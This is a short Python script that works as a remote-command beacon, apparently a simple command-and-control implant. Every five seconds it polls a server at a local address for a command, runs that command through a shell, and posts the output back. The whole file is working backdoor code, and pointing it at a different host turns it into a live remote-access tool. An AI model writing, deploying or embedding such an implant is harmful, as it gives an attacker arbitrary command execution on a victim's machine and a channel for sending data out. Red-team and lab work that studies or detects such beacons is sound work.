import requests
import subprocess
import time

SERVER = "http://127.0.0.1:5000"

def get_command():
    r = requests.post(f"{SERVER}/beacon")
    return r.json().get("command")

def send_result(output):
    requests.post(
        f"{SERVER}/result",
        json={"output": output}
    )

while True:
    cmd = get_command()

    if cmd:
        try:
            result = subprocess.check_output(
                cmd, shell=True, stderr=subprocess.STDOUT
            )
            send_result(result.decode())
        except Exception as e:
            send_result(str(e))

    time.sleep(5)
